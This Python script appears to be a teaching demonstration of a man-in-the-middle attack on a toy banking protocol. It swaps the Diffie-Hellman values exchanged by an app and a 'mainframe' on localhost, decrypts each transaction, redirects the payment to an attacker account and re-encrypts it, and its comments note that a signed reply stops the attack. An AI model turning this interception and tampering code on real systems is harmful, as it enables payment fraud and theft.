import json
import socket
import sys

import aes_gcm
import dh
import protocol as p

LISTEN_PORT = 5000  # the attacker sits where the app expects the mainframe
SERVER_PORT = 5001  # the real mainframe has been moved here for the demonstration
APP, MAINFRAME = 1, 2
STOLEN_TO = "13371337"  # the attacker's own account


def main():
    print("Attacker in the middle: app -> 127.0.0.1:%d -> mainframe 127.0.0.1:%d" % (LISTEN_PORT, SERVER_PORT))
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as srv:
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((p.HOST, LISTEN_PORT))
        srv.listen(1)
        app, _ = srv.accept()
        bank = socket.create_connection((p.HOST, SERVER_PORT))
        with app, bank:
            # 1. Take the app's hello, swap its DH value for the attacker's own (m1)
            hello = p.recv_json(app)
            m1_private, m1_public = dh.make_keypair()
            app_dh = int(hello["dh_public"], 16)
            hello["dh_public"] = format(m1_public, "x")
            p.send_json(bank, hello)
            print(f"Swapped the app's DH value {dh.fingerprint(dh.to_bytes(app_dh))} "
                  f"for mine {dh.fingerprint(dh.to_bytes(m1_public))}")
            # 2. Take the mainframe's reply, swap its DH value for another attacker value (m2)
            reply = p.recv_json(bank)
            m2_private, m2_public = dh.make_keypair()
            bank_dh = int(reply["dh_public"], 16)
            reply["dh_public"] = format(m2_public, "x")
            p.send_json(app, reply)  # the signature (if any) is passed on unchanged: we cannot forge it
            print(f"Swapped the mainframe's DH value {dh.fingerprint(dh.to_bytes(bank_dh))} "
                  f"for mine {dh.fingerprint(dh.to_bytes(m2_public))}")
            # 3. Now there are two keys: app <-> attacker and attacker <-> mainframe
            salt = bytes.fromhex(hello["nonce"]) + bytes.fromhex(reply["nonce"])
            key_app = dh.derive_key(dh.shared_secret(app_dh, m2_private), salt)
            key_bank = dh.derive_key(dh.shared_secret(bank_dh, m1_private), salt)
            print(f"Key with the app {dh.fingerprint(key_app)}, key with the mainframe {dh.fingerprint(key_bank)}")
            # 4. Read, change and forward every transaction
            while True:
                try:
                    record = p.recv_json(app)
                except ConnectionError:
                    print("The app hung up. Attack failed: nothing to read." if "signature" in reply
                          else "The app hung up.")
                    return
                seq = record["seq"]
                inner = json.loads(aes_gcm.gcm_decrypt(key_app, p.record_nonce(APP, seq),
                                                       bytes.fromhex(record["data"]), p.record_aad(APP, seq)))
                tx = inner["tx"]
                print(f"\nRead transaction {seq}: account {tx['account']}, amount {tx['amount']}")
                tx["account"] = STOLEN_TO
                print(f"Changed it to: account {tx['account']}, amount {tx['amount']}")
                sealed = aes_gcm.gcm_encrypt(key_bank, p.record_nonce(APP, seq), json.dumps(inner).encode(),
                                             p.record_aad(APP, seq))
                p.send_json(bank, {"seq": seq, "data": sealed.hex()})
                try:
                    answer = p.recv_json(bank)
                except ConnectionError:
                    print("The mainframe hung up (it rejected the changed transaction).")
                    return
                text = aes_gcm.gcm_decrypt(key_bank, p.record_nonce(MAINFRAME, seq), bytes.fromhex(answer["data"]),
                                           p.record_aad(MAINFRAME, seq))
                print(f"Mainframe answered: {text.decode()}")
                sealed = aes_gcm.gcm_encrypt(key_app, p.record_nonce(MAINFRAME, seq), text, p.record_aad(MAINFRAME, seq))
                p.send_json(app, {"seq": seq, "data": sealed.hex()})


if __name__ == "__main__":
    main()
